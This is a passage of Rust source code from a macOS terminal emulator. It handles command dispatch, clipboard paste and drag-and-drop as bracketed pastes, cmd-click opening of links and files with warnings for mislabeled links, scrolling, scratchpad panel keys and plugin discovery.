                    self.send_user(&sid, &[0x0c]);
                }
            }
            // Saved like the settings page's font size (they are the same).
            "bigger" => {
                let s = self.renderer.font_size + 1.0;
                self.set_font_size_saved(s)
            }
            "smaller" => {
                let s = self.renderer.font_size - 1.0;
                self.set_font_size_saved(s)
            }
            "reset_font" => self.set_font_size_saved(crate::settings::FONT_DEFAULT),
            "rerender" => self.rerender(wid),
            "info" | "version" | "zenteru" => self.show_splash(wid),
            "music" | "music_focus" | "play" | "pause" | "mute" | "unmute" | "volume" => self.music(wid, name, ""),
            "palette" => {
                self.open_commands(wid);
            }
            "focus_panel" => {
                if let Some(w) = self.win(wid) {
                    if w.panel.is_some() {
                        w.focus = if w.focus == Focus::Panel { Focus::Terminal } else { Focus::Panel };
                        w.dirty = true;
                    }
                }
            }
            "sudo_auth" => {
                if let Some(sid) = self.win(wid).and_then(|w| w.active_session()).map(String::from) {
                    let exe = std::env::current_exe().map(|p| p.to_string_lossy().into_owned()).unwrap_or_else(|_| "zenteru".into());
                    let cmd = format!("{} sudo-auth", input::shell_quote(&exe));
                    // Typed, not run: the user reviews and presses Enter.
                    self.send_user(&sid, cmd.as_bytes());
                }
            }
            n if n.starts_with("tab_") => {
                if let Ok(i) = n[4..].parse::<usize>() {
                    if let Some(w) = self.win(wid) {
                        if i == 9 {
                            w.active = w.tabs.len().saturating_sub(1);
                        } else if i >= 1 && i <= w.tabs.len() {
                            w.active = i - 1;
                        }
                        w.dirty = true;
                    }
                }
            }
            _ => {}
        }
    }

    // ---- clipboard / selection / drop ---------------------------------

    pub fn selection_text(&self, sid: &str) -> Option<String> {
        let s = self.sessions.get(sid)?;
        let sel = s.selection.as_ref()?;
        let (a, b) = sel.ordered();
        let t = s.s.term.lock().unwrap();
        let text = t.text_range((a.line, a.col), (b.line, b.col));
        Some(text.lines().map(str::trim_end).collect::<Vec<_>>().join("\n"))
    }

    pub fn copy(&mut self, wid: &str) {
        let Some(wi) = self.win_index(wid) else { return };
        if self.windows[wi].focus == Focus::Panel {
            return;
        }
        if let Some(sid) = self.windows[wi].active_session().map(String::from) {
            if let Some(t) = self.selection_text(&sid) {
                if !t.is_empty() {
                    platform::set_clipboard_text(&t);
                }
            }
        }
    }

    pub fn paste(&mut self, wid: &str) {
        let Some(wi) = self.win_index(wid) else { return };
        if let Some(text) = platform::clipboard_text() {
            if self.windows[wi].focus == Focus::Panel {
                // Scratchpads keep line breaks; a one-line input doesn't.
                let multi = self.windows[wi].panel.as_ref().and_then(|id| self.panels.get(id)).is_some_and(|p| p.is_scratchpad());
                let text = if multi { text.replace("\r\n", "\n").replace('\r', "\n") } else { text.replace("\r\n", " ").replace('\n', " ") };
                if let Some(p) = self.windows[wi].panel.clone().and_then(|id| self.panels.get_mut(&id)) {
                    p.insert(&text);
                    p.preedit.clear();
                    if let Some(d) = p.pads.get(p.pad) {
                        d.follow.set(true);
                    }
                }
                self.windows[wi].dirty = true;
                return;
            }
            if self.windows[wi].on_settings() {
                let line = text.lines().next().unwrap_or("").to_string();
                self.settings_text(wid, &line);
                return;
            }
            self.paste_into_session(wid, &text);
            return;
        }
        let items = platform::pasteboard_items(&platform::pasteboard());
        if !items.is_empty() {
            if let Some(sid) = self.windows[wi].active_session().map(String::from) {
                self.drop_items(&sid, Json::Arr(items), "paste");
            }
        }
    }

    /// Text for the window's active session that the user did not type key
    /// by key (the clipboard, a dropped selection): sent as a paste, in
    /// brackets when the program asked for them, so it can't run by itself.
    fn paste_into_session(&mut self, wid: &str, text: &str) {
        let Some(w) = self.win(wid) else { return };
        // Drawn whether or not the program answers: the selection goes,
        // and the view returns to the bottom.
        w.dirty = true;
        let Some(sid) = w.active_session().map(String::from) else { return };
        let modes = self.sessions[&sid].s.term.lock().unwrap().modes.clone();
        let bytes = input::encode_paste(text, &modes);
        self.send_user(&sid, &bytes);
    }

    /// Text dropped onto the window. Into a session it goes as a paste
    /// (bracketed when the program asked for it), not as typed keys: a
    /// newline in text dragged over from a web page must not press Enter.
    /// Fields of ours (palette, panel, settings) and a password prompt take
    /// it as typed, as before.
    pub fn drop_text(&mut self, wid: &str, text: &str) {
        let Some(w) = self.windows.iter().find(|w| w.id == wid) else { return };
        let sid = w.active_session().filter(|_| w.palette.is_none() && w.focus == Focus::Terminal).map(String::from);
        // The tty is asked now, as for typing: the flag is otherwise as old
        // as the last tick, and ticks come only when something happens.
        if let Some(sid) = &sid {
            self.sync_password_mode(sid);
        }
        match sid.filter(|sid| self.sessions.get(sid).is_some_and(|s| !s.pwd.active)) {
            Some(_) => self.paste_into_session(wid, text),
            None => self.insert_text(wid, text),
        }
    }

    /// Files / image data dropped or pasted: ask drop handlers in turn,
    /// then fall back to inserting quoted paths.
    pub fn drop_items(&mut self, sid: &str, items: Json, source: &str) {
        let handlers: Vec<String> = self.api.as_ref().map(|a| a.registrations("drop_handler").into_iter().map(|r| r.handler).collect()).unwrap_or_default();
        self.try_drop(sid, items, source, handlers);
    }

    fn try_drop(&mut self, sid: &str, items: Json, source: &str, mut rest: Vec<String>) {
        if rest.is_empty() {
            let paths: Vec<String> = items.as_arr().iter().filter_map(|i| i.get("path").as_str()).map(input::shell_quote).collect();
            if !paths.is_empty() {
                let text = paths.join(" ") + " ";
                self.send_user(sid, text.as_bytes());
            }
            return;
        }
        let handler = rest.remove(0);
        let Some(api) = &self.api else { return };
        let Some(reg) = api.registration(&handler) else {
            self.try_drop(sid, items, source, rest);
            return;
        };
        let args = Json::obj().with("session_id", sid).with("source", source).with("items", items.clone());
        let id = api.call(reg.conn, &handler, args);
        let timeout = reg.params.get("timeout_ms").as_i64().unwrap_or(5000).clamp(100, 15000) as u64;
        self.calls.insert(
            id,
            CallWait {
                kind: PendingCall::Drop { session: sid.to_string(), items, source: source.to_string(), rest },
                deadline: Instant::now() + Duration::from_millis(timeout),
            },
        );
    }

    /// Ask the title providers about every session whose own title, folder
    /// or program isn't what they were last asked about. A session has one
    /// question out at a time: what changes meanwhile is asked about when
    /// the answer is there.
    fn ask_titles(&mut self) {
        let Some(api) = &self.api else { return };
        let providers: Vec<(ConnId, String)> = api.registrations("title_provider").into_iter().map(|r| (r.conn, r.handler)).collect();
        if self.title_providers.as_ref() != Some(&providers) {
            // Others answer from now on: what was asked before is void.
            self.calls.retain(|id, c| {
                let void = matches!(c.kind, PendingCall::Title { .. });
                if void {
                    api.forget(id);
                }
                !void
            });
            self.sessions.values_mut().for_each(|s| (s.title_asked, s.new_job) = (None, None));
            self.title_providers = Some(providers.clone());
            if providers.is_empty() {
                let sids: Vec<String> = self.sessions.keys().cloned().collect();
                sids.iter().for_each(|sid| self.provide_title(sid, None));
            }
        }
        if providers.is_empty() {
            return;
        }
        let now = Instant::now();
        let mut ask = Vec::new();
        for (sid, s) in &mut self.sessions {
            if self.calls.values().any(|c| matches!(&c.kind, PendingCall::Title { session, .. } if session == sid)) {
                s.new_job = None;
                continue;
            }
            let command = s.s.job_name();
            if s.title_asked.as_ref().is_some_and(|f| f.command != command) {
                if s.new_job.as_ref().is_none_or(|(job, _)| *job != command) {
                    s.new_job = Some((command, now));
                    continue;
                }
                if s.new_job.as_ref().is_some_and(|(_, since)| *since + JOB_SETTLED > now) {
                    continue;
                }
            }
            s.new_job = None;
            let facts = TitleFacts { title: s.own_title(), cwd: s.s.cwd(), command };
            if s.title_asked.as_ref() != Some(&facts) {
                s.title_asked = Some(facts);
                ask.push(sid.clone());
            }
        }
        let handlers: Vec<String> = providers.into_iter().map(|(_, h)| h).collect();
        for sid in ask {
            self.try_title(&sid, handlers.clone());
        }
    }

    /// Ask the next title provider in `rest`; after the last one the session
    /// has its own title.
    fn try_title(&mut self, sid: &str, mut rest: Vec<String>) {
        let Some(facts) = self.sessions.get(sid).and_then(|s| s.title_asked.clone()) else { return };
        let Some(api) = &self.api else { return };
        while !rest.is_empty() {
            let handler = rest.remove(0);
            let Some(reg) = api.registration(&handler) else { continue };
            let args = Json::obj().with("session_id", sid).with("title", facts.title).with("cwd", facts.cwd).with("command", facts.command);
            let id = api.call(reg.conn, &handler, args);
            let timeout = reg.params.get("timeout_ms").as_i64().unwrap_or(5000).clamp(100, 15000) as u64;
            self.calls.insert(id, CallWait { kind: PendingCall::Title { session: sid.to_string(), rest }, deadline: Instant::now() + Duration::from_millis(timeout) });
            return;
        }
        self.provide_title(sid, None);
    }

    /// The title a provider gave a session; none or a blank one leaves it
    /// its own.
    fn provide_title(&mut self, sid: &str, title: Option<&str>) {
        let title = title.map(|t| t.replace(char::is_control, " ").trim().to_string()).filter(|t| !t.is_empty());
        let Some(s) = self.sessions.get_mut(sid).filter(|s| s.provided != title) else { return };
        s.provided = title;
        let wid = s.window_id.clone();
        if let Some(w) = self.win(&wid) {
            w.dirty = true;
        }
        self.emit("layout", None, Json::obj());
    }

    fn call_done(&mut self, id: &str, result: Result<Json, Json>) {
        let Some(c) = self.calls.remove(id) else { return };
        let v = result.unwrap_or(Json::Null);
        match c.kind {
            PendingCall::Completion { session } => self.finish_completion(&session, v),
            PendingCall::Drop { session, items, source, rest } => match v.get("text").as_str() {
                Some(t) => {
                    let t = t.to_string();
                    self.send_user(&session, t.as_bytes());
                }
                None => self.try_drop(&session, items, &source, rest),
            },
            PendingCall::Title { session, rest } => match v.get("title").as_str() {
                Some(t) => self.provide_title(&session, Some(t)),
                None => self.try_title(&session, rest),
            },
            PendingCall::Command => {}
            PendingCall::Relay { conn, id } => {
                if let Some(api) = &self.api {
                    api.reply(conn, &id, Ok(v));
                }
            }
        }
    }

    // ---- mouse --------------------------------------------------------

    /// Cell under a point (pixels), clamped to the grid.
    pub fn cell_at(&self, wi: usize, x: f32, y: f32) -> (usize, usize) {
        let l = &self.windows[wi].layout;
        let col = ((x - l.term_x) / l.cell_w).floor().clamp(0.0, (l.cols - 1) as f32) as usize;
        let row = ((y - l.term_y) / l.cell_h).floor().clamp(0.0, (l.rows - 1) as f32) as usize;
        (col, row)
    }

    pub fn terminal_mouse(&mut self, wid: &str, x: f32, y: f32, btn: MouseButton, action: MouseAction, clicks: isize, mods: Mods) {
        let Some(wi) = self.win_index(wid) else { return };
        if action == MouseAction::Press && btn == MouseButton::Left {
            // Buttons drawn over the terminal: notices and the password banner.
            let hits = &self.windows[wi].hits;
            if let Some((id, act, _)) = hits.notices.iter().find(|(_, _, r)| inside(*r, x, y)).cloned() {
                self.notice_click(wid, id, act);
                return;
            }
            if inside(hits.touch_id, x, y) {
                self.set_up_touch_id(wid);
                return;
            }
            if let Some((send, _)) = hits.secret.iter().find(|(_, r)| inside(*r, x, y)).cloned() {
                if let Some(sid) = self.windows[wi].active_session().map(String::from) {
                    self.secret_choice(&sid, send);
                }
                return;
            }
        }
        if self.windows[wi].on_settings() {
            self.windows[wi].focus = Focus::Terminal;
            if action == MouseAction::Press && btn == MouseButton::Left {
                self.settings_mouse(wid, x, y);
            }
            return;
        }
        let Some(sid) = self.windows[wi].active_session().map(String::from) else { return };
        let (col, row) = self.cell_at(wi, x, y);
        // The pointer merely passing over (no button) changes nothing to
        // draw, unless it brings the focus back from the side panel.
        let passing = action == MouseAction::Motion && btn == MouseButton::None;
        if !passing || self.windows[wi].focus != Focus::Terminal {
            self.windows[wi].dirty = true;
        }
        self.windows[wi].focus = Focus::Terminal;
        if self.open_click(wid, &sid, btn, action, col, row, mods) {
            return;
        }
        let Some(s) = self.sessions.get_mut(&sid) else { return };
        let (mouse_mode, modes) = {
            let t = s.s.term.lock().unwrap();
            (t.modes.mouse, t.modes.clone())
        };
        // Programs that track the mouse get events, unless ⇧ is held.
        if mouse_mode != MouseMode::Off && !mods.shift {
            if let Some(b) = input::encode_mouse(btn, action, col, row, mods, &modes) {
                s.s.write(&b);
            }
            return;
        }
        if btn != MouseButton::Left {
            return;
        }
        let t = s.s.term.lock().unwrap();
        let abs = t.view_abs(row);
        let range_at = |unit: u8, line: u64, col: usize| unit_range(&t, unit, line, col);
        match action {
            MouseAction::Press => {
                s.menu = None;
                let unit = match clicks {
                    2 => 1,
                    3 => 2,
                    _ => 0,
                };
                let origin = range_at(unit, abs, col);
                drop(t);
                s.sel_origin = Some((origin.0, origin.1, unit));
                // Double / triple click select right away; a single click
                // only selects once the pointer moves.
                s.selection = (unit > 0).then(|| Selection { anchor: origin.0, head: origin.1 });
            }
            MouseAction::Motion => {
                let Some((o0, o1, unit)) = s.sel_origin else { return };
                let cur = range_at(unit, abs, col);
                drop(t);
                s.selection = extend_selection((o0, o1), cur, unit).map(|(a, h)| Selection { anchor: a, head: h });
            }
            MouseAction::Release => {
                drop(t);
                s.sel_origin = None;
            }
        }
        s.s.dirty.store(true, Ordering::Release);
    }

    /// ⌘-click / ⌃-click on a link, folder or file opens it (see
    /// `open_click`), even when a program tracks the mouse. True when the
    /// event was spent on that.
    fn open_click(&mut self, wid: &str, sid: &str, btn: MouseButton, action: MouseAction, col: usize, row: usize, mods: Mods) -> bool {
        use crate::open_click::Target;
        let Some(s) = self.sessions.get_mut(sid) else { return false };
        if action != MouseAction::Press || btn != MouseButton::Left {
            // The press opened something: swallow the rest of that click.
            if s.open_click && btn != MouseButton::None {
                if action == MouseAction::Release {
                    s.open_click = false;
                }
                return true;
            }
            return false;
        }
        s.open_click = false;
        if !(mods.cmd || mods.ctrl) || mods.alt || mods.shift {
            return false;
        }
        let cwd = s.s.cwd().map(PathBuf::from);
        let target = {
            let t = s.s.term.lock().unwrap();
            crate::open_click::target_at(&t, t.view_abs(row), col, cwd.as_deref())
        };
        let Some(target) = target else { return false };
        s.open_click = true;
        s.selection = None;
        s.sel_origin = None;
        let name = |p: &std::path::Path| p.file_name().map_or_else(|| p.display().to_string(), |n| n.to_string_lossy().into_owned());
        match target {
            Target::Url(url) => self.open_externally(wid, url.clone(), url, false),
            Target::File(p) => self.open_externally(wid, p.to_string_lossy().into_owned(), name(&p), false),
            Target::Reveal(p) => self.open_externally(wid, p.to_string_lossy().into_owned(), name(&p), true),
            Target::Unnamed(p) => self.notice(wid, &format!("not opened: this link leads to {}, which its text doesn't name", p.display()), None),
            Target::Mislabeled { says, leads } => {
                let text = format!("this link's text says {says}, but it leads to {leads}");
                self.notice(wid, &text, Some(crate::notices::NoticeAction::Open(leads)));
            }
            Target::Dir(p) => {
                self.new_tab(wid, None, Some(&p.to_string_lossy()), None);
            }
            Target::Script(p) => self.open_script(wid, &p),
        }
        true
    }

    /// `open` a URL or file in its default app, off the main thread, and
    /// say how it went. `reveal`: show the file in Finder instead
    /// (one that would launch something else if opened).
    fn open_externally(&mut self, wid: &str, what: String, label: String, reveal: bool) {
        let tx = self.jobs_tx.clone();
        let tab = self.win(wid).and_then(|w| w.active_tab_id());
        let wid = wid.to_string();
        std::thread::spawn(move || {
            let mut open = std::process::Command::new("/usr/bin/open");
            if reveal {
                open.arg("-R");
            }
            let r = match open.arg(&what).output() {
                Ok(o) if o.status.success() && reveal => Ok(format!("shown in finder, as opening it would launch something: {label}")),
                Ok(o) if o.status.success() => Ok(format!("opened {label}")),
                Ok(o) => Err(format!("couldn't open {label}: {} · check that an app can open it (finder → get info → open with)", String::from_utf8_lossy(&o.stderr).trim())),
                Err(e) => Err(format!("couldn't open {label}: {e}")),
            };
            let _ = tx.send(JobDone { window: wid, tab, result: r, retry: None });
            crate::view::wake_service();
        });
    }

    /// A clicked script: ask, showing what would be typed to run it.
    fn open_script(&mut self, wid: &str, path: &std::path::Path) {
        let Some(plan) = open_plan(path).filter(|p| p.line.is_some()) else {
            self.notice(wid, &format!("couldn't open {}: it is neither a script, a file nor a folder", path.display()), None);
            return;
        };
        let name = path.file_name().unwrap_or(path.as_os_str()).to_string_lossy().into_owned();
        self.ask(crate::close_guard::Question::Script { window: wid.to_string(), name, plan });
    }

    /// A shell in the script's folder, in a new tab, that runs it.
    fn run_script(&mut self, wid: &str, plan: OpenPlan) {
        let Some((_, sid)) = self.new_tab(wid, None, Some(&plan.cwd.to_string_lossy()), None) else { return };
        self.enter_first(&sid, plan.line.unwrap_or_default());
    }

    /// Enter `line` in a new session. zsh and bash mark their prompts: it
    /// waits for the first one, or the tty would echo it above the prompt as
    /// well. For another shell, or one that takes long to start, the tty
    /// holds it.
    pub fn enter_first(&mut self, sid: &str, line: String) {
        if let Some(s) = self.sessions.get_mut(sid) {
            let marks = matches!(s.s.shell.as_str(), "zsh" | "bash");
            s.first_line = Some((line, Instant::now() + if marks { FIRST_PROMPT_MAX } else { Duration::ZERO }));
        }
    }

    /// Enter the first lines whose shells are ready.
    fn run_first_lines(&mut self, now: Instant) {
        let ready: Vec<String> = self.sessions.iter().filter(|(_, s)| s.first_line.as_ref().is_some_and(|l| l.1 <= now || s.s.at_prompt())).map(|(sid, _)| sid.clone()).collect();
        for sid in ready {
            self.enter_first_line(&sid);
        }
    }

    fn enter_first_line(&mut self, sid: &str) {
        if let Some((line, _)) = self.sessions.get_mut(sid).and_then(|s| s.first_line.take()) {
            self.send_user(sid, format!("{line}\r").as_bytes());
        }
    }

    pub fn scroll(&mut self, wid: &str, x: f32, y: f32, dy_px: f64, precise: bool) {
        let Some(wi) = self.win_index(wid) else { return };
        let l = self.windows[wi].layout.clone();
        if x >= l.panel_x && l.panel_w > 0.0 {
            let pad_under = self.windows[wi].hits.pads.iter().position(|h| x >= h.rect[0] && x < h.rect[0] + h.rect[2] && y >= h.rect[1] && y < h.rect[1] + h.rect[3]);
            if let Some(p) = self.windows[wi].panel.clone().and_then(|id| self.panels.get_mut(&id)) {
                let lines = (dy_px / l.cell_h as f64).round() as isize;
                if let Some(d) = pad_under.and_then(|i| p.pads.get(i)) {
                    // Render clamps it to the text.
                    d.top.set((d.top.get() as isize - lines).max(0) as usize);
                    d.follow.set(false);
                } else {
                    p.scroll = (p.scroll as isize + lines).max(0) as usize;
                }
            }
            self.windows[wi].dirty = true;
            return;
        }
        if self.windows[wi].on_settings() {
            self.settings_scroll(wid, if precise { dy_px } else { dy_px * 3.0 * l.scale });
            return;
        }
        let Some(sid) = self.windows[wi].active_session().map(String::from) else { return };
        let (col, row) = self.cell_at(wi, x, y);
        let Some(s) = self.sessions.get_mut(&sid) else { return };
        s.scroll_accum += if precise { dy_px / l.cell_h as f64 } else { dy_px * 3.0 / l.cell_h as f64 * l.scale };
        let lines = s.scroll_accum.trunc() as isize;
        if lines == 0 {
            return;
        }
        s.scroll_accum -= lines as f64;
        let mut t = s.s.term.lock().unwrap();
        let modes = t.modes.clone();
        if modes.mouse != MouseMode::Off {
            let btn = if lines > 0 { MouseButton::WheelUp } else { MouseButton::WheelDown };
            let mut out = Vec::new();
            for _ in 0..lines.unsigned_abs().min(10) {
                if let Some(b) = input::encode_mouse(btn, MouseAction::Press, col, row, Mods::default(), &modes) {
                    out.extend(b);
                }
            }
            drop(t);
            s.s.write(&out);
        } else if t.alt_screen() && modes.alt_scroll {
            let k = if lines > 0 { Key::Up } else { Key::Down };
            let b = input::encode_key(&k, Mods::default(), &modes).repeat(lines.unsigned_abs());
            drop(t);
            s.s.write(&b);
        } else {
            t.scroll_view(lines);
            drop(t);
        }
        s.s.dirty.store(true, Ordering::Release);
    }

    // ---- panels -------------------------------------------------------

    fn panel_key(&mut self, wid: &str, key: &Key, mods: Mods, has_marked: bool) -> bool {
        let Some(wi) = self.win_index(wid) else { return true };
        let Some(pid) = self.windows[wi].panel.clone() else {
            self.windows[wi].focus = Focus::Terminal;
            return true;
        };
        if has_marked {
            return false;
        }
        if self.panels.get(&pid).is_some_and(|p| p.is_scratchpad()) {
            return self.pad_key(wi, &pid, key, mods);
        }
        let conn = self.panels.get(&pid).map(|p| p.conn);
        let Some(p) = self.panels.get_mut(&pid) else { return true };
        match key {
            Key::Escape => {
                if p.selection().is_some() {
                    p.anchor = None;
                } else {
                    self.windows[wi].focus = Focus::Terminal;
                }
            }
            Key::Enter => {
                let text = std::mem::take(&mut p.input);
                p.cursor = 0;
                p.anchor = None;
                p.input_secret = false;
                p.scroll = 0;
                if !text.trim().is_empty() {
                    // To the plugin whose panel it is, and no other.
                    if let (Some(api), Some(conn)) = (&self.api, conn) {
                        api.emit_to(conn, "panel", Json::obj().with("panel_id", pid.as_str()).with("type", "input").with("text", text));
                    }
                }
            }
            Key::Backspace | Key::Delete => {
                if !p.delete_selection() {
                    let back = *key == Key::Backspace;
                    let n = p.len_chars();
                    let (from, to) = match (back, mods.cmd, mods.alt) {
                        (true, true, _) => (0, p.cursor),
                        (true, _, true) => (word_left_chars(&p.input, p.cursor), p.cursor),
                        (true, _, _) => (p.cursor.saturating_sub(1), p.cursor),
                        (false, true, _) => (p.cursor, n),
                        (false, _, true) => (p.cursor, word_right_chars(&p.input, p.cursor)),
                        (false, _, _) => (p.cursor, (p.cursor + 1).min(n)),
                    };
                    if from < to {
                        p.anchor = Some(from);
                        p.cursor = to;
                        p.delete_selection();
                    }
                }
            }
            Key::Left | Key::Right | Key::Home | Key::End => {
                let n = p.len_chars();
                let left = matches!(key, Key::Left | Key::Home);
                // Without ⇧, an arrow collapses a selection to its edge.
                if !mods.shift && matches!(key, Key::Left | Key::Right) && !mods.cmd && !mods.alt {
                    if let Some((a, b)) = p.selection() {
                        p.move_to(if left { a } else { b }, false);
                        self.windows[wi].dirty = true;
                        return true;
                    }
                }
                let to = match (key, mods.cmd, mods.alt) {
                    (Key::Home, ..) | (Key::Left, true, _) => 0,
                    (Key::End, ..) | (Key::Right, true, _) => n,
                    (Key::Left, _, true) => word_left_chars(&p.input, p.cursor),
                    (Key::Right, _, true) => word_right_chars(&p.input, p.cursor),
                    (Key::Left, ..) => p.cursor.saturating_sub(1),
                    _ => (p.cursor + 1).min(n),
                };
                p.move_to(to, mods.shift);
            }
            Key::Tab => {
                if !p.modes.is_empty() {
                    let i = p.modes.iter().position(|m| *m == p.mode).map_or(0, |i| (i + 1) % p.modes.len());
                    p.mode = p.modes[i].clone();
                    let mode = p.mode.clone();
                    if let (Some(api), Some(conn)) = (&self.api, conn) {
                        api.emit_to(conn, "panel", Json::obj().with("panel_id", pid.as_str()).with("type", "mode").with("mode", mode));
                    }
                }
            }
            Key::Up => p.scroll += 1,
            Key::Down => p.scroll = p.scroll.saturating_sub(1),
            Key::Text(t) if mods.ctrl && t == "u" => {
                p.input.clear();
                p.cursor = 0;
                p.anchor = None;
            }
            Key::Text(t) if mods.ctrl && t == "a" => p.move_to(0, mods.shift),
            Key::Text(t) if mods.ctrl && t == "e" => {
                let n = p.len_chars();
                p.move_to(n, mods.shift);
            }
            Key::Text(_) if mods.ctrl => {}
            Key::Text(_) => return false,
            _ => {}
        }
        self.windows[wi].dirty = true;
        true
    }

    /// Keys in a scratchpad pad: a multi-line text area. Enter is a
    /// newline, Tab / ⇧Tab move between pads, ↑/↓ move by screen line.
    fn pad_key(&mut self, wi: usize, pid: &str, key: &Key, mods: Mods) -> bool {
        let Some(p) = self.panels.get_mut(pid) else { return true };
        let hit = self.windows[wi].hits.pads.get(p.pad).cloned().unwrap_or_default();
        let n = p.len_chars();
        let (ls, le) = p.line_bounds();
        match key {
            Key::Escape => {
                if p.selection().is_some() {
                    p.anchor = None;
                } else {
                    self.windows[wi].focus = Focus::Terminal;
                }
            }
            Key::Enter => p.insert("\n"),
            Key::Tab => {
                let k = p.pads.len();
                let to = if mods.shift { (p.pad + k - 1) % k } else { (p.pad + 1) % k };
                p.focus_pad(to);
            }
            Key::Backspace | Key::Delete => {
                if !p.delete_selection() {
                    let back = *key == Key::Backspace;
                    let (from, to) = match (back, mods.cmd, mods.alt) {
                        (true, true, _) => (if p.cursor == ls { ls.saturating_sub(1) } else { ls }, p.cursor),
                        (true, _, true) => (word_left_chars(&p.input, p.cursor), p.cursor),
                        (true, _, _) => (p.cursor.saturating_sub(1), p.cursor),
                        (false, true, _) => (p.cursor, if p.cursor == le { (le + 1).min(n) } else { le }),
                        (false, _, true) => (p.cursor, word_right_chars(&p.input, p.cursor)),
                        (false, _, _) => (p.cursor, (p.cursor + 1).min(n)),
                    };
                    if from < to {
                        p.anchor = Some(from);
                        p.cursor = to;
                        p.delete_selection();
                    }
                }
            }
            Key::Left | Key::Right if !mods.shift && !mods.cmd && !mods.alt && p.selection().is_some() => {
                let (a, b) = p.selection().unwrap();
                p.move_to(if *key == Key::Left { a } else { b }, false);
            }
            Key::Left | Key::Right | Key::Home | Key::End => {
                let to = match (key, mods.cmd, mods.alt) {
                    (Key::Home, ..) | (Key::Left, true, _) => ls,
                    (Key::End, ..) | (Key::Right, true, _) => le,
                    (Key::Left, _, true) => word_left_chars(&p.input, p.cursor),
                    (Key::Right, _, true) => word_right_chars(&p.input, p.cursor),
                    (Key::Left, ..) => p.cursor.saturating_sub(1),
                    _ => (p.cursor + 1).min(n),
                };
                p.move_to(to, mods.shift);
            }
            Key::Up | Key::Down | Key::PageUp | Key::PageDown => {
                let up = matches!(key, Key::Up | Key::PageUp);
                let to = if mods.cmd || hit.lines.is_empty() {
                    if up { 0 } else { n }
                } else {
                    let step = if matches!(key, Key::PageUp | Key::PageDown) { hit.rows.max(2) - 1 } else { 1 };
                    let (line, col) = crate::textfield::position_of(&hit.lines, p.cursor.min(n));
                    if up && line == 0 {
                        0
                    } else if !up && line + 1 >= hit.lines.len() {
                        n
                    } else {
                        let target = if up { line.saturating_sub(step) } else { (line + step).min(hit.lines.len() - 1) };
                        crate::textfield::char_at(&hit.lines, target, col as f32 + 0.5)
                    }
                };
                p.move_to(to.min(n), mods.shift);
            }
            Key::Text(t) if mods.ctrl && t == "u" => {
                p.anchor = Some(ls);
                p.delete_selection();
            }
            Key::Text(t) if mods.ctrl && t == "k" => {
                p.anchor = Some(if p.cursor == le { (le + 1).min(n) } else { le });
                p.delete_selection();
            }
            Key::Text(t) if mods.ctrl && t == "a" => p.move_to(ls, mods.shift),
            Key::Text(t) if mods.ctrl && t == "e" => p.move_to(le, mods.shift),
            Key::Text(_) if mods.ctrl => {}
            Key::Text(_) => return false,
            _ => {}
        }
        if let Some(d) = p.pads.get(p.pad) {
            d.follow.set(true);
        }
        self.windows[wi].dirty = true;
        true
    }

    /// A scratchpad button: append pad `pad`'s text (all of it, or its
    /// selection) to the window's terminal as if pasted, without Enter.
    /// The text never leaves the core (secret pads included).
    pub fn pad_append(&mut self, wid: &str, pid: &str, pad: usize, all: bool) {
        let Some(p) = self.panels.get(pid) else { return };
        if pad >= p.pads.len() {
            return;
        }
        let secret = p.pads[pad].secret;
        let what = if p.pads[pad].label.is_empty() { "the pad".to_string() } else { p.pads[pad].label.clone() };
        let text = p.pad_text(pad, all).unwrap_or_default().replace("\r\n", "\n");
        if text.is_empty() {
            let msg = if all { format!("{what} is empty: type or paste into it first") } else { format!("nothing is selected in {what}: select some text in it first") };
            self.notice(wid, &msg, None);
            return;
        }
        let Some(sid) = self.win(wid).and_then(|w| w.active_session()).map(String::from) else { return };
        self.sync_password_mode(&sid);
        let Some(s) = self.sessions.get_mut(&sid) else { return };
        if s.pwd.active {
            // A password field: type it (one line) into the hidden field.
            let line = text.split('\n').next().unwrap_or("").to_string();
            s.preedit.clear();
            s.menu = None;
            self.send_user(&sid, line.as_bytes());
        } else {
            s.preedit.clear();
            s.menu = None;
            let modes = s.s.term.lock().unwrap().modes.clone();
            let bytes = input::encode_paste(&text, &modes);
            self.send_user(&sid, &bytes);
        }
        if let Some(w) = self.win(wid) {
            w.focus = Focus::Terminal;
            w.dirty = true;
        }
        let n = zenteru_text::text::grapheme_count(&text);
        let msg = if secret { format!("appended a secret ({n} characters)") } else { format!("appended {n} characters") };
        self.say(wid, &msg);
    }

    /// A panel's event, for the connection that made the panel and no
    /// other: its input can be a token typed for one plugin.
    fn emit_panel(&self, pid: &str, data: Json) {
        if let (Some(api), Some(p)) = (&self.api, self.panels.get(pid)) {
            api.emit_to(p.conn, "panel", data.with("panel_id", pid));
        }
    }

    pub fn panel_action(&mut self, pid: &str, msg: u64, action: &str) {
        self.emit_panel(pid, Json::obj().with("type", "action").with("message_id", msg).with("action_id", action));
    }

    pub fn panel_mode(&mut self, pid: &str, mode: &str) {
        if let Some(p) = self.panels.get_mut(pid) {
            p.mode = mode.to_string();
        }
        self.emit_panel(pid, Json::obj().with("type", "mode").with("mode", mode));
    }

    pub fn close_panel_ui(&mut self, wid: &str) {
        if let Some(w) = self.win(wid) {
            if let Some(pid) = w.panel.clone() {
                w.focus = Focus::Terminal;
                let shown = self.panels.get_mut(&pid).is_some_and(|p| std::mem::take(&mut p.visible));
                self.relayout(wid);
                if shown {
                    self.emit_panel(&pid, Json::obj().with("type", "hidden"));
                }
            }
        }
    }

    // ---- plugins ------------------------------------------------------

    pub fn start_plugins(&mut self) {
        let Some(api) = &self.api else { return };
        let sock = api.socket_path.clone();
        let found = match self.python.take() {
            Some(search) => search.join().ok().flatten(),
            None => platform::find_python(),
        };
        let Some(python) = found else {
            eprintln!("zenteru: no python 3.11+ found; plugins disabled (set ZENTERU_PYTHON)");
            return;
        };
        let mut dirs = vec![self.resources.join("plugins"), platform::support_dir().join("plugins")];
        dirs.dedup();
        let mut entries: Vec<(String, PathBuf, PathBuf)> = Vec::new();
        for d in dirs {
            let Ok(rd) = std::fs::read_dir(&d) else { continue };
            for e in rd.flatten() {
                let manifest = e.path().join("plugin.json");
                let Ok(txt) = std::fs::read_to_string(&manifest) else { continue };
                let Ok(m) = Json::parse(&txt) else { continue };
                if m.get("autostart").as_bool() == Some(false) {
                    continue;
                }
                let name = m.get("name").as_str().unwrap_or("plugin").to_string();
                if entries.iter().any(|(n, _, _)| *n == name) {
                    continue;
                }
                let entry = e.path().join(m.get("entry").as_str().unwrap_or("main.py"));
                entries.push((name, entry, e.path()));
            }
        }
        // iTerm2-style AutoLaunch scripts.
        if let Ok(rd) = std::fs::read_dir(platform::support_dir().join("Scripts/AutoLaunch")) {
            for e in rd.flatten() {
                let p = e.path();
